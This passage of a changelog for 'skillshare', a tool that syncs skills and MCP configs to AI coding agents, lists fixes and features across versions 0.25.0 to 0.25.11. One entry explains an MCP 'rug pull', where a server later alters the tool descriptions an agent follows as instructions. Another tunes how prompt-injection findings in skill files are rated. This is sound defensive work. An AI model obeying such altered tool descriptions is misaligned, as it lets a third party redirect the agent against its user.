- **Git tokens no longer show up in `ps`** — a token from `GITHUB_TOKEN`, `GITLAB_TOKEN` or another token variable was written into the clone URL that git hands to its HTTPS helper, so any user on the machine could read it with `ps` while a clone or fetch ran. git now gets the token from a credential helper scoped to the host, and the token stays in the git process's environment. While a token applies to a host, git no longer asks your own credential helper or keychain for it, and stores nothing there. Refs: #565.

#### Update

- **`update --all` leaves unchanged skills alone** — grouped updates reinstalled every skill on every run and reported each one as updated, because the up-to-date check read per-skill metadata files that the move to `.metadata.json` had removed. A skill already at the upstream commit, or whose folder did not change, is now skipped and counted as up to date in the summary, in `--json` (`up_to_date`) and in the operations log. This applies to `--all`, `--group`, and several skills named with `-p`; `--force` reinstalls them anyway. Refs: #564.
  ```bash
  skillshare update --all          # unchanged skills are counted as up to date
  skillshare update --all --force  # reinstall every skill
  ```
- **A repository that cannot be fetched is reported** — when `update --all` or `--group` could not clone a repository, its skills were counted as skipped with no explanation. `update` now prints a warning that names the repository and the git error, with credentials in the URL, including query tokens, removed.
- **Skills with symlinks update when a link target changes** — a skill folder can hold a symlink to a file elsewhere in its repository. Install copies the target, but the folder's git tree hash ignores the target's content, so after the target changed `update` skipped the skill and `check` reported it up to date. A skill whose folder contains a symlink is now compared by commit: `update` reinstalls it whenever the upstream commit moves, and `check` reports an update. Refs: #572.

#### Upgrade

- **An open dashboard keeps working after `upgrade`** — `upgrade` pre-downloads the new version's UI assets and removed every other cached version, including the one a running `skillshare ui` server still loads pages from, so navigating the open dashboard broke. The pre-upgrade version's assets are now kept as well. Restart the UI server between upgrades: a second upgrade without a restart can still remove the oldest server's assets.

## [0.25.11] - 2026-10-13

### New Features

#### MCP
- **Warn about MCP servers that run unpinned packages or images** — `mcp check` now flags a local server whose launcher fetches code at every start without an exact version, so a compromised release cannot reach your machine on the next Agent launch unnoticed. It reads only `command` and `args`; nothing is downloaded or started.
  ```bash
  skillshare mcp check            # ! npx runs @upstash/context7-mcp without a pinned version
  ```
  - `npx`, `uvx` and `pipx run` warn when a package has no exact version: none, `latest`, a dist-tag such as `next`, a range such as `^1.2`, or a `==1.*` wildcard. Every npx `--package` and uvx `--with` package is checked.
  - `docker run` and `podman run` warn on an image with no tag or `latest`; an image pinned by tag but not by `@sha256:` digest is a note, since a tag can move.
  - The warning also shows in `doctor` and on the dashboard's MCP page, in every dashboard language. Warnings never change the exit code. The docs' own MCP examples now name exact versions.
- **Detect tool definitions that change after you reviewed them** — `mcp check --live` records each tool's name, description and input schema the first time a server answers, and warns when a tool's description or schema changes or a new tool appears. An Agent reads those descriptions as instructions, and a server can change them later (a "rug pull"). The warning repeats until you accept the new definitions:
  ```bash
  skillshare mcp check --live                              # pins tools on the first run
  skillshare mcp check docs --live --accept-tools -g       # accept docs' current tools
  ```
  - Only hashes are stored, in `mcp/tool-pins.json` of the state directory; a check without `--live` never reads or writes them. A removed tool is a note.
  - Each `--accept-tools` is written to the operations log (`skillshare log`) with the servers it accepted. An unreadable pin file is never overwritten; move it away to pin again.

### Bug Fixes

#### Backup

- **Cleanup removes incomplete backups an interruption left behind** — a backup interrupted mid-copy left a hidden `.snapshot-*` directory that `backup --cleanup` never found, so it kept using disk space. Cleanup now removes these, even when there are no completed snapshots, and `--cleanup --dry-run` lists them. A backup still being written is skipped and reported as busy; run cleanup again after it finishes. Refs: #556.
  ```bash
  skillshare backup --cleanup --dry-run    # preview, including abandoned incomplete directories
  ```

#### List

- **The detail panel lists every Agent a skill or agent is synced to** — the **Targets** row in `skillshare list` showed only Agents linked in merge mode with flat names. It now also lists Agents that get the skill through copy or symlink mode or under `standard` or `prefixed` naming, and an agent's detail panel shows its Agents for the first time. A target with skills turned off, or a skill you disable with `t`, no longer lists a target.

## [0.25.10] - 2026-10-13

### New Features

#### Dashboard

- **Open an Agent's MCP config folder** — each detected Agent on the MCP page now has **Open folder** next to **Open in editor** and **Copy path**. It opens the folder that holds the config file in the file manager (Finder, File Explorer, or the default handler on Linux), so you can open `opencode.json` or `.cursor/mcp.json` in any program without setting `$EDITOR`. Before the Agent has written its file, it opens the closest folder that exists. Like **Open in editor**, it shows only when the dashboard is opened on the machine running it. Refs: #538.
- **A project's MCP files on its MCP tab** — on the **Projects** page, each project's **MCP** tab now lists that project's Agent files: the project's Agents, the ones its own servers go to, and any other whose file is already there. Each row shows the file name and **Copy path**, plus **Open folder** and **Open in editor** on the dashboard's machine. Refs: #538.

## [0.25.9] - 2026-10-13

### New Features

#### Dashboard

- **Open an Agent's MCP file from the MCP page** — each detected Agent on the MCP page now has **Open in editor** next to **Copy path**, which opens its MCP config file, such as `opencode.json` or `.cursor/mcp.json`. It uses the same editor as a skill's **Open in editor**: `$VISUAL` or `$EDITOR`, then an installed GUI editor, then the system default. The button shows only for files that exist and only when the dashboard is opened on the machine running it, since the editor starts there. Refs: #538.

### Bug Fixes

#### Config

- **Commands keep YAML anchors, aliases and merge keys** — a command that writes `config.yaml`, such as `skillshare target a --add-exclude 'old-*'`, wrote anchors under `targets` and `projects` out in full, so a target that shared a list through `*shared` got its own copy and stopped following later edits. Anchors, aliases and merge keys (`<<: *base`, `<<: [*a, *b]`) are now kept, along with their comments. Refs: #546.
  ```yaml
  targets:
    a:
      skills:
        path: /tmp/a
        include: &shared
          - demo
    b:
      skills:
        path: /tmp/b
        include: *shared
  ```
  - Editing the anchored value still reaches every alias and every mapping that merges it, including a key added to or removed from it.
  - A command that changes only an aliased or merged copy gives that copy its own value and leaves the anchor alone.
  - Still written out: a merge source written inline without an anchor (`<<: {a: 1}`) and anchors defined inside one.

#### Sync

- **`sync -p` no longer rewrites the project config when nothing moved** — in project mode, a `.metadata.json` record whose folder was deleted by hand made sync look for moved skills, and that pass then added every remote install in the source folder to the project's `skills:` list, `.gitignore` and `skills.lock.json`. This hit projects whose source folder is shared with the global source. Sync now writes entries only for skills it actually found moved, and leaves the three files unchanged when none did. Refs: #547.

#### Plugins

- **Pi extension rules that depend on the Pi version show as unknown** — Pi 1.2.0 rewrites resource-filter patterns such as `~/…`, `file://…` and, on Windows, `~\…` and `/c/…` before matching, while older Pi compares them as written. Skillshare cannot tell which Pi will read the rules, so the dashboard now marks extensions decided by such a pattern as unknown and names the pattern, instead of guessing whether they load. Exact rules also follow Pi's own normalization now: a leading `.\` is dropped, and `\` becomes `/` on Windows.

#### Dashboard

- **Open in editor accepts a quoted editor path** — `$VISUAL` and `$EDITOR` can now hold a quoted path with spaces, so an editor outside `PATH` works on Windows. Refs: #538.
  ```powershell
  $env:EDITOR = '"C:\Program Files\Notepad++\notepad++.exe"'
  ```

## [0.25.8] - 2026-10-12

### Bug Fixes

#### Plugins

- **Oh My Pi plugins install from Git sources on macOS** — adding a plugin from a GitHub or other HTTPS Git source to Oh My Pi on macOS was always refused with `The reviewed OMP runtime destination must be verified empty. Nothing was installed or replaced.` Skillshare clones the source into the system temp folder, which on macOS sits under `/var`, a link to `/private/var`, and the OMP install check refused any linked folder on the path, including that temp clone. A local plugin folder under a linked parent folder was refused the same way. Sources are now read through their real path; links inside a plugin source are handled as before. Refs: #544.
  ```bash
  skillshare plugin add https://github.com/ayghri/i-have-adhd --target omp -g
  ```

## [0.25.7] - 2026-10-12

### Bug Fixes

#### Plugins

- **Oh My Pi plugins install on OMP releases after 18.6.1** — Skillshare required exactly OMP 18.6.1, so on any newer release the dashboard refused to install with `Installation requires OMP 18.6.1, a reviewed source and a verified cache root`, and plugin removal and standalone extension selection were read-only. Any OMP 18.6.1 or later is now accepted. The OMP sources these features rely on (plugin cache, registry, `omp plugin` output, project anchor, extension loading and the native file lock) are unchanged from 18.6.1 through 18.10.2, and install and removal were run against a real OMP 18.8.7. Older, prerelease and unrecognized versions stay blocked. Refs: #543.

#### Dashboard

- **Plugin update rows keep long names readable** — in the **Update N** dialog, a plugin installed to several Agents squeezed its name next to the Agent labels and versions. The name now has its own line, Agent labels and `old → new` versions wrap, and the row status no longer pushes them aside.

## [0.25.6] - 2026-10-12

### New Features

#### Dashboard

- **Faster batch plugin updates** — the Plugins page's **Update N** dialog now hands the picks to the server in one run: each plugin is previewed once and that plan is applied, plugins from the same source share one read of it, and the config reloads once at the end. **Stop after this one** lets the plugin under way finish and starts no other, and closing the page no longer cuts an install short. Rows show `old → new` per Agent, a row an interrupted run never finished is marked failed, and when everything is current the dialog lists each plugin with its Agent and version.
  - An Agent whose source moved since the check, or that the check did not show, installs nothing. An npm package in Pi is the exception, since Pi installs whatever npm names latest, and it is no longer flagged as moved on every update.
- **Shared memory on the dashboard** — once memory is created in **Extras → Memory**, the **Dashboard → Memory** section shows up to four recently updated notes; click one to open it. Update times come from the note file, so edits made outside Skillshare count too, and untouched starter notes are shown apart. The Memory tab shows the note count and latest update, and the browser remembers **Expand/Collapse** across notes and reloads. **Create memory** restores missing starter notes without replacing existing ones.

#### Memory

- **Memory tools: try, review and dream** — **Use with agents → Memory tools**, also opened from the dashboard Memory section, copies prompts for your own agent to run:
  - **Try across sessions** writes a test line to `INDEX.md`, checks from a fresh conversation that the note is read, then removes the line.
  - **Review this session** proposes reusable lessons from the corrections and repeated mistakes in the current conversation, checks existing project docs and checks first, and ranks proposals by impact.
  - **Dream** compares saved notes across sessions for recurring patterns and for duplicate, stale, contradictory or broken-link notes.

  Every change is proposed with paths and before/after text and waits for your approval; writes go through version-checked Skillshare CLI commands with backups. The tools stay disabled until the memory source is confirmed. With the updated built-in skill, you can also ask your agent to review the session or dream directly. Skillshare never runs, launches or schedules an agent, and never reads private conversation history.

### Bug Fixes

#### MCP

- **Turning off a global server in one project works in OpenCode 2** — OpenCode 2 replaces a global server with the project entry of the same name and drops an entry without its `type` and `command` or `url`, so the `{"enabled": false}` Skillshare wrote for a `disabled` server under `mcp.projects` left the server on. The project entry now also carries the global server's `type` and executable name, or its URL's scheme and host, which OpenCode 1 and 2 both read as off. Args, env, headers and the rest of the URL stay out of the project file. Refs: #538.
  ```yaml
  mcp:
    projects:
      ~/work/app:
        servers:
          company-docs:
            disabled: true
            targets: [opencode]
  ```
  - In project mode, or when the global config does not define the server, only the switch can be written, and `sync` says OpenCode 2 ignores it.
  - To turn the server back on, remove the `disabled` entry and sync: re-enabling it inside OpenCode starts it with only what the project file holds.
- **Importing an OpenCode 2 config reads `mcp.servers`** — import listed `servers` as one broken server. It now imports each server in that section and skips the `mcp.timeout` defaults.

#### Plugins

- **Plugins sync to OpenCode 2** — OpenCode 2 prints `opencode v2.0.27` for `--version`, which Skillshare did not recognize, so plugin sync to OpenCode 2 was blocked and imported OpenCode plugins were never updated.
- **An imported Claude plugin updates to what its marketplace holds** — updating a plugin imported from Claude failed with `native update returned version 1.7.1; expected 1.7.0`, because the check expected the version recorded at import. The marketplace decides that version, so the update now records what was installed. A plugin added from a reviewed source is still checked against the reviewed version. Refs: #535.

#### Sync

- **Prefixed naming keeps skills whose `name:` differs from their folder** — `target_naming: prefixed` rewrites `name:` in every copy, yet sync skipped a skill whose `name:` did not match its folder, so a tracked repo that is itself a skill could never sync. Only `standard` naming requires the match now; name format rules still apply. Switching away from `prefixed` copies such a skill again under its new name and removes the old copy. The dashboard's skipped-skills hint now says whether skills were skipped for their name or for a folder collision. Refs: #530.

#### Dashboard

- **Sync Now after an update only when there is something to sync** — after a successful update on the Updates tab, the dashboard always offered **Sync Now**, although existing symlinks already read the updated source. It now checks for pending sync changes of that kind and offers **Sync Now** only when there are some; a failed check shows the error with **Retry** instead of saying everything is up to date.

## [0.25.5] - 2026-10-11

### New Features

#### Install

- **Move installed skills and folders without losing their records** — `skillshare move` moves skills, or whole folders of skills, to another folder of the source and takes the install record with them: the `.metadata.json` entry and accepted audit findings, the project lockfile pin and `config.yaml` group, the project `.gitignore` line and a literal `.skillignore` line. Moving an installed skill by hand left its record behind, so the next `install` or **Install missing** started over. Refs: #510.
  ```bash
  skillshare move react-best-practices frontend      # one skill into frontend/
  skillshare move pdf docx office                    # several skills
  skillshare move frontend archive                   # a whole folder -> archive/frontend/
  skillshare move react-best-practices frontend -n   # preview
  ```
  - A move never syncs. It prints `skillshare sync`, which renames the links in your targets. `--dry-run`/`-n` previews, `--json` reports each name with a stable `error_code`, and `-p` works in project mode.
  - Everything is checked before anything is renamed, and a folder moves whole or not at all. Refused: a skill or folder inside a tracked repo or below a followed source link, a destination inside a skill or a tracked repo, and a short name that matches several skills (use the full path). A target name collision needs `--force`. A target `include`/`exclude` rule that decides differently for the new flat name is warned about; `config.yaml` is not changed.
  - `install --into` now refuses a folder inside a skill or a tracked checkout, with the same codes.
- **`sync` adopts a skill moved by hand** — after a plain `mv`, the next `sync` moves the install record, accepted audit findings and project lock pin to the new path, when exactly one unchanged copy with that name exists. Before, only `install` or **Install missing** did, so `update` and `uninstall` could not find the skill after `mv` + `sync`. `sync` never removes a record; `--dry-run` adopts nothing. Refs: #523.

#### Dashboard

- **Move to folder** — select skills and choose **Move to folder…**, or open a folder's menu and choose **Move whole folder…**; the skill page has the same entry. The dialog previews the new paths and link names, blocks a folder move when any item is refused and says why, offers **Move anyway** only for a name collision, and ends with **Sync now**.
- **Pick an existing folder when installing into a folder** — the *Into folder* field of the install dialog lists the source root and every existing folder with its skill count. **New folder…** opens a step that builds the path and shows the resulting link name before you confirm.
- **Update plugins in one batch** — the Plugins page checks for updates when it opens and shows `old → new` on each row. The header button reads **Update N** when something is behind and opens one dialog that lists every plugin with an update, ticked by default, with each Agent it is installed on; one button updates the picks in turn and shows waiting, updating, updated, failed or skipped per row, with **Stop after this one** and a **Retry** that sends only the failed Agents. Imported installs Skillshare cannot update, and sources that no longer provide a compatible plugin, are listed apart. Applied results update the page, so no re-check is needed. Refs: #527.

### Bug Fixes

#### Config

- **`config.yaml` keeps its comments** — every command that wrote the config (`target`, `config set`, installing a tracked repo, and the matching dashboard actions) re-encoded the file and dropped its comments. Comments now stay with their key; a comment on a key the command removed moves in front of the next key. `registry.yaml` keeps its comments the same way. Fixes: #525.

## [0.25.4] - 2026-10-10

### New Features

#### Sync

- **Prefixed target naming for skills from tracked repos** — `target_naming: prefixed` names each skill inside a tracked repo `<repo>-<name>`, in the copied folder and in the copy's `name:`, so same-named skills from different repos (for example two `prototype` skills) both reach the tool instead of being skipped as a collision under `standard`. A name that already starts with the repo name is not prefixed again (`_bmad/skills/bmad-ux` stays `bmad-ux`). Local skills keep their standard name, and the source is never changed. It works in copy mode only. Refs: #497.
  ```bash
  skillshare target claude --mode copy --target-naming prefixed
  skillshare sync
  ```
  - Switching between `flat`, `standard` and `prefixed` renames managed entries in place, and copies are copied again so their `name:` matches the new naming. If a local skill already holds the new name, the skill stays under its old entry, and `diff` reports that folder as `Local only, skill kept under old name`.
  - A target that resolves to `prefixed` outside copy mode fails validation; `status`, `doctor` and, for the targets in `targets:`, `target list` flag it before you sync, and `target list --json` adds a `warning` field. `target add` gives a new target copy mode when it would inherit `prefixed`, and says so.
  - When prefixing is what makes two names collide, sync suggests renaming the other skill or re-tracking the repo with `--name`, since a tracked skill cannot be renamed in `SKILL.md`.
  - The dashboard's Naming control, the TUI naming picker and the JSON schemas offer `prefixed`; the dashboard disables it outside copy mode and says why.

#### Dashboard

- **Shared skills folder conflicts are shown where you change them** — when another target writes the same skills folder, the target page warns under the mode, naming or filter control whose change would make the two syncs undo each other, and offers to use the other target's value. The Sync page's folder conflict notice now lists which settings differ, with a link to the target page.
- **Tighter Skills toolbar and a pinned Hub header** — the Skills toolbar no longer sits about 60px below the tabs, and the Hub header now pins like the Skills toolbar, with padding and a bottom line once it sticks.

### Bug Fixes

#### Sync

- **Targets sharing a skills folder with a different mode or naming are reported** — only `include` and `exclude` were compared, so two targets that undid each other on every sync got the generic shared-folder hint. `sync` and `doctor` now warn that their settings differ. Naming is not compared when both targets use `symlink` mode, which ignores it. Refs: #498.
- **Switching a target from copy back to merge replaces its copies with links** — the copies stayed real folders, so `status` and `doctor` kept saying "run skillshare sync" while sync changed nothing until `sync --force`. Merge sync now replaces copies that copy mode made and that were not edited since; edited copies and folders you made yourself are still kept until `sync --force`. If the same sync also changes `target_naming`, as leaving `prefixed` does, a renamed copy is removed even if edited; the backup of a plain `sync` keeps it. `diff` and the dashboard Sync page say which copies will be replaced by a link.
- **A `SKILL.md` that starts with a UTF-8 BOM is read** — files saved by Notepad and other Windows editors had no readable name, so `standard` naming skipped them, the dashboard viewer and editor missed their frontmatter, and `audit` reported the BOM as HIGH `hidden-unicode`. A BOM at the start of the file is now skipped; one later in the file is still reported.
- **Skills skipped by naming checks are listed** — sync only printed a count (`1 skill(s) skipped (naming validation)`). It now lists the first five with their reason, then `... and N more`.
- **No duplicate-name line on every sync** — the dim "N duplicate skill names (isolated by ...)" line was printed on every sync, even when nothing was wrong.

#### Sources

- **A skills source folder named like a tool folder is read again** — since 0.24.4, a `sources.skills` folder whose own name is a target folder name, such as `.skillshare` or `.claude`, was skipped as a whole, so `list` showed no skills and `sync` removed links it had made before. Folders with those names inside the source are still skipped. Refs: #511.
- **An agents source in a hidden folder is read** — a `sources.agents` folder such as `~/.agents` found no agents. Hidden folders inside it are still skipped.

#### Dashboard

- **AGENTS.md targets update immediately** — adding, removing, or changing a target, or saving `config.yaml`, now refreshes instruction queries instead of leaving the target list and instruction paths cached until a page reload or cache expiry.

#### Target

- **`--mode` and `--target-naming` in one command are both applied** — only `--mode` was saved. Both are now checked together and saved once, and an invalid pair leaves the config unchanged.
  ```bash
  skillshare target cursor --mode copy --target-naming standard
  ```

#### Install and collect

- **`collect` picks up only skills** — `collect`, `collect --force` and the dashboard scan also collected folders without a `SKILL.md`, such as scratch folders in a target. They are now left out, and the dashboard refuses to collect such a folder.
- **`install <path> --track` accepts a local git repository** — `--track` rejected local paths, also with `--branch`. A path at the root of a git repository, including a bare repository, is now cloned like `file:///path`; any other folder gets an error that points to `file://`.
  ```bash
  skillshare install ~/code/team-skills --track
  ```
- **`install --track --force` keeps the existing repo until the new clone is in place** — it removed the tracked repo before cloning, so a failed clone, for example of a missing branch, lost it. A local source (path or `file://` URL) that is, or lies inside, that tracked repo is now refused instead of being deleted.
- **Moving an installed skill to another folder keeps its source** — after an installed skill was moved with `mv` (for example into a group folder), the dashboard's **Install missing** and a bare `skillshare install` installed it again at its old path, leaving two copies that both synced. They now recognize the moved copy — same name, files unchanged since install, and only one such copy — and move its install record to the new folder instead. In project mode its `.skillshare/.gitignore` rule moves with it. Refs: #510.

## [0.25.3] - 2026-10-08

### New Features

#### Extras

- **Choose which files each target syncs** — a folder extra used to send every file to every target. Each target can now set `include` and `exclude` patterns in `.gitignore` syntax, matched on the path inside the source. In `merge` mode the next sync removes links to files that stop matching; `copy` mode keeps files it copied before. Filters are refused for `symlink` mode and single-file extras, and `sync` warns when an `include` pattern matches no file. A negated include such as `!draft.md` is not reported as unmatched. Refs: #435.
  ```bash
  skillshare extras init docs --target ~/.claude/docs --include index.md --include learning.md
  skillshare extras docs --target ~/.cursor/docs --add-exclude "draft*"
  ```
  - On an extra with more than one target, the filter flags need `--target`, like `--mode`.
  - Filters written by hand in the config are validated before sync, so a malformed pattern such as `[` stops the sync instead of pruning every link.
  - Switching a filtered target to `symlink`, from the dashboard or the `extras list` mode picker, is refused.
- **Edit targets and extras in the dashboard** — **Edit target** changes a target's folder, file name, mode, flatten setting and filters with a live preview. **Edit extra** renames an extra or points it at another source folder. A moved target or source drops the links left at the old place and syncs right away; links into a source folder that was already moved or deleted are relinked too. The config is saved before old links are removed, so a failed save leaves the targets working.

#### Install

- **Install config entries from the dashboard** — what `skillshare install` with no arguments restores is now offered in the dashboard: the **Updates** tab and the install dialog show **Install all** when the config lists entries that are not installed. In project mode they install into the project's `.skillshare/skills`. The install summary counts tracked repos and their skills apart from standalone skills.
- **Prune skills deleted upstream** — after a check, skills removed from their source repo are listed with **Prune** and **Prune all** on the **Updates** tab, which move them to the trash for 7 days. Prune appears only after a check in the current session.
- **New tracked repos are named `_<owner>-<repo>`** — `alice/skills` and `bob/skills` install as `_alice-skills` and `_bob-skills` instead of colliding. Existing installs keep their names, and repeating `install --track` for a repo cloned earlier under its old name reuses that checkout instead of cloning a second copy.
  ```bash
  skillshare install github.com/alice/skills --track   # → _alice-skills
  ```

#### Sync

- **Include filters that select no skill are explained** — the CLI says the filter adds nothing to that target. The dashboard's Sync page, sync dialogs and Git Sync (after a pull) show one notice per project, or per global target, saying the target gets no skills, with **Edit filter** linking to where the filter is set. No notice is shown while a followed source link cannot be read, since the skill list is incomplete then.
- **Calmer Sync page** — targets that get the same changes share one card listing the skills by folder, and the summary and the **Sync** button stay in view while the list scrolls. **Discard all** moves skills that no target has received yet to the trash, after a confirmation. A tracked repo is offered only when none of its skills has been synced, and skills already live through a `symlink`-mode target are left out.
- **Skills page** — the toolbar and group headings stay in view while scrolling, **New skill** and **Link folder** are in the **Install** menu, filters are remembered in the browser, and **Update repo** is in the repo menu.

### Bug Fixes

#### Extras

- **`--remove-target --prune` keeps a symlink target that does not link to the source** — the CLI removed a `symlink`-mode target wherever it pointed, so a link repointed at your own folder could be lost. Like the dashboard, it now removes only a link to the extra's source, and warns and leaves anything else. Refs: #491.
  - Windows junctions created when Developer Mode is off are recognized as links to the source, so they are removed instead of left behind.
  - A real folder reached through a symlinked parent of the source is kept instead of failing with "not a symlink".
  - When the target cannot be inspected, for example because of a permission error, the target stays in the config and the error is reported, so you can retry.

#### Dashboard

- **A skill and an agent with the same name show as two sync rows** — `reviewer` and `reviewer.md` were merged into one row while the header counted two changes.
- **Update check statuses are kept per folder** — `a/foo` and `b/foo` shared one status, so a result for one was shown for the other.
- **Collapsed groups no longer use up Skills list paging** — their items took places on the 100-item page, hiding later groups behind **Show more**.
- **Context submenus stay open** — moving from one submenu to another and back quickly closed the first one a moment after it opened.

## [0.25.2] - 2026-10-07

### Bug Fixes

#### Tracked repositories

- **Tracked repos installed with `--into` are treated as repos** — `install --track --into <dir>` places the checkout at `<dir>/_repo`, but discovery only recognized a repo at the top level. Its skills were listed as ordinary skills, counted outside the repo in `list` and `status`, grouped wrongly in the dashboard tree, and `uninstall <dir>/_repo` could not remove it as a repo. `list`, `status`, `check`, the dashboard and `uninstall` now treat it as the tracked repo it is. Refs: #470.
  ```bash
  skillshare install github.com/team/skills --track --into devops
  skillshare uninstall devops/_skills
  ```
- **Updating a tracked repo from the dashboard keeps it tracked** — the Update button reinstalled the repo as a regular skill and dropped its tracked state, after which `skillshare update <repo>` failed with "matches multiple items". The dashboard now pulls the repo like the CLI does. An entry that was already rewritten is repaired on the repo's next update, from the CLI or the dashboard. Refs: #473.
- **`update` and `uninstall` accept `org/team` for a repo installed with `--into org`** — the shorthand worked only for the dashboard's single update; the batch update, `update`, `update -p` and `uninstall` looked for `_org/team` and failed. Every entry point now resolves `org/team` to `org/_team`. A skill or folder that exists at the typed path still wins, and a name that matches more than one repo is an error rather than a guess.
  ```bash
  skillshare update devops/skills
  skillshare uninstall devops/skills --dry-run
  ```
- **Only `_`-prefixed git checkouts are tracked repos** — a plain git checkout in the source, such as a skill cloned by hand, was updated with `git pull` by the dashboard's batch update, `update --group` and `update -p`, and `reconcile` marked it as tracked. It is now handled as a regular skill everywhere. An old entry with `tracked: true` keeps its source and branch; only the flag is cleared on the next reconcile. Refs: #476.
- **Removing part of a tracked repo is refused** — `uninstall` moved a skill or folder out of a tracked repo's checkout, leaving the repo with deleted files. It now fails with `inside a tracked repo; uninstall the repo instead`, even with `--force`. Skills under a followed source link can still be removed one at a time.
- **A nested tracked repo no longer takes over a top-level repo's metadata** — when `org/_team` had no metadata entry and a top-level `_team` existed, reconcile moved `_team`'s entry, with its source, to `org/_team`, and the wrong source stayed there. Each repo now keeps its own entry; entries from the older registry format are still recognized. Refs: #478.
- **The dashboard shows owner/repo for skills inside a tracked repo** — skills in a subfolder of a tracked repo, such as `_skills/skills/engineering/tdd`, had no source, so their cards on the Updates tab showed only `tracked`. Refs: #467.
- **A skill at the root of a tracked repo appears under its repo in the dashboard tree** — it was listed beside the repo instead of inside it.

#### Dashboard

- **The Pi Extensions tab tells packages from plugins** — every entry Skillshare manages was titled `Plugins · <name>` with a box icon, so a Pi package installed through the Plugins page looked like a plugin. A Pi package now reads `Package · <name>` with Pi's black and white mark, and a plugin reads `Plugin · <name>`.

#### Audit

- **SDK `system:` parameters in Markdown examples no longer block installs** — API examples in skill documentation, such as those in anthropics/skills, were reported as CRITICAL prompt injection, so the default policy blocked their install and update. Recognized SDK parameter shapes are now HIGH: the default policy warns, `--strict` still blocks, and explicit instructions to hide content remain CRITICAL. Refs: #468.
  - Generic disclosure restrictions now use the HIGH rule `prompt-injection-5`. Existing overrides or accepted findings for `prompt-injection-4` do not carry over to it.
- **Shell analysis follows commands across Markdown boundaries** — a blank line inside raw HTML or a comment split a shell data flow in two, and a code fence whose info string used a tab was skipped. Both are now analyzed.
- **Custom disclosure rules keep their exclusions** — replacing a built-in disclosure rule's regex dropped its whole-line exclusions. They are now kept, including when only the severity or `enabled` state is overridden.

## [0.25.1] - 2026-10-07

### New Features

#### One shared instruction file, and your own, in the same file

- **`prepend` and `append` modes for single-file extras** — tools without `@import`, such as Codex, Gemini CLI and Cursor, could only take a shared instruction file as a symlink or copy, which replaced the tool's own file. `prepend` and `append` write the shared file's content into the target file as a managed block at the top or end and leave the rest of the file alone. When the source changes, the next sync replaces the block in place. A block edited by hand is not overwritten: `extras list` shows the target as `modified` until you copy the edit back to the source or reapply the block. Refs: #436.
  ```bash
  skillshare extras init team-agents --file AGENTS.md --source ~/dotfiles/team \
    --target ~/.codex --mode append
  skillshare sync extras
  ```
- **The AGENTS.md tab offers `prepend` and `append`** — the mode picker lists them with `import` as the modes that keep the tool's own file. Each target row's path opens the file it writes, with skillshare's blocks tinted, a hand-edited block in the warning colour with **Collect** and **Reapply**, and a link to the target page for editing.

#### Doctor

- **`doctor` honors OpenCode's switches for external skills** — OpenCode also reads `~/.claude/skills` and `~/.agents/skills`, so `doctor` warned about every overlap and the warning could not be silenced. OpenCode loads one skill per name, so a skill synced to both folders is fine: `doctor` now warns only about skills OpenCode loads from another target's folder that are missing from its own, including ones you keep there by hand, and names them. When `OPENCODE_DISABLE_CLAUDE_CODE_SKILLS`, `OPENCODE_DISABLE_CLAUDE_CODE` or `OPENCODE_DISABLE_EXTERNAL_SKILLS` is set where skillshare runs, `doctor`, `sync` and the dashboard treat that folder as skipped. Refs: #458.
  ```
  ! opencode loads 1 skill missing from its own folder, from: claude
  ```

#### Dashboard

- **Uninstall a tracked repo with uncommitted changes from the dashboard** — the dashboard refused such a repo, or one whose git status could not be read, with no way past it. It now says why and asks again, then moves the repo to the trash as it is, like `uninstall --force`.

### Bug Fixes

- **Installing a git submodule path is refused instead of leaving an empty folder** — skillshare does not fetch submodules, so installing one reported success with nothing in it, a path inside one failed with a misleading "does not exist", and whole-repo installs dropped its skills silently. The error now names the submodule, its pinned commit and its upstream URL, and `install`, `--track` and `update` warn about each submodule they skip. Credentials in a submodule URL are never shown. Refs: #433.
- **Scripts stay executable when a skill is downloaded through the content API** — when sparse checkout was not available, the GitHub, Gitea and CNB fallbacks wrote every file without the exec bit. A file that starts with `#!` is now executable. Refs: #439.
- **Plugin changes keep a symlinked `config.yaml`** — `plugin add` and `plugin update` replaced a `config.yaml` linked from a dotfiles folder with a regular file, so the shared config never got the change, and they ignored `preserve_tilde_on_save`. A plugin source spelled with `~` also made `plugin update` fail with "snapshot ownership conflict". Refs: #460, #461.
- **A project's config can no longer be pointed outside the project** — a cloned project could link `.skillshare/config.yaml`, or its `sources.mcp` file, to any file you can write, and the next save, plugin, hook or MCP change, or the dashboard's config editor, would rewrite it. These writes now refuse a destination outside the project and name the link. A global config still writes through its link.
- **The dashboard recognizes a project made with `init -p --visible`** — it looked only for `.skillshare/config.yaml`, so a project in `skillshare/` was reported as having no config and the MCP page missed its override conflict. Refs: #437.
- **The config schemas accept every valid key** — editors flagged `plugins`, `cnb_hosts`, `gitea_hosts`, `extras_source`, `log` and a skill's `kind` as unknown. Refs: #438.
- **Codex and Gemini agent conversion works inside ESM projects** — in a project whose `package.json` sets `"type": "module"`, the bundled Codex and Gemini extensions failed with `require is not defined`. The dashboard's Sync page now shows a short cause for a failure, with the full output expandable and copyable.
- **The floating action bar stays on one line** — on the Pi and Oh My Pi pending-changes bars, wide content wrapped and overflowed the bar.

## [0.25.0] - 2026-10-06

### New Features

#### Serve skills over MCP

- **`skillshare mcp serve`** — serves your skills read-only over MCP, for Agents that cannot reach the synced folders, such as one in a throwaway VM or behind an MCP gateway. It implements the [Skills extension](https://modelcontextprotocol.io/seps/2640-skills-extension) (SEP-2640): each skill is one entry with its full frontmatter and a manifest of its files with their `sha256` digest and size. Most Agents do not support the extension yet, so the server also offers two tools, `list_skills` and `read_skill`, which any Agent that uses MCP tools can call; a client that declares the extension gets the skills natively and does not see the tools. Changes in the source show up within 5 seconds without a restart. Refs: #428.
  ```bash
  skillshare mcp serve                       # stdio, every enabled skill
  skillshare mcp serve --target claude       # only what the claude target selects
  skillshare mcp serve --check               # list skipped skills and exit
  SKILLSHARE_MCP_TOKEN=change-me skillshare mcp serve --http 0.0.0.0:8765 \
    --tls-cert cert.pem --tls-key key.pem    # HTTPS for other machines
  ```
  - Global by default; `-p` serves the project in the current directory.
  - A skill is skipped, with a warning on stderr, when it breaks the Agent Skills format (for example its `name` differs from its directory), is over 512 files or 16 MiB, or contains a nested skill that is not served.
  - `--http` on a non-loopback address requires `SKILLSHARE_MCP_TOKEN` and HTTPS through `--tls-cert` and `--tls-key`, or a loopback address behind a TLS proxy. Cross-origin browser requests are refused.
  - Do not connect local Agents that already sync skills; they would see each skill twice.
- **A Skillshare tab in the dashboard's Add server** — adds `skillshare mcp serve` as an MCP server, with the target and scope to serve, so the Agents you sync it to can read your skills.

#### Followed source links

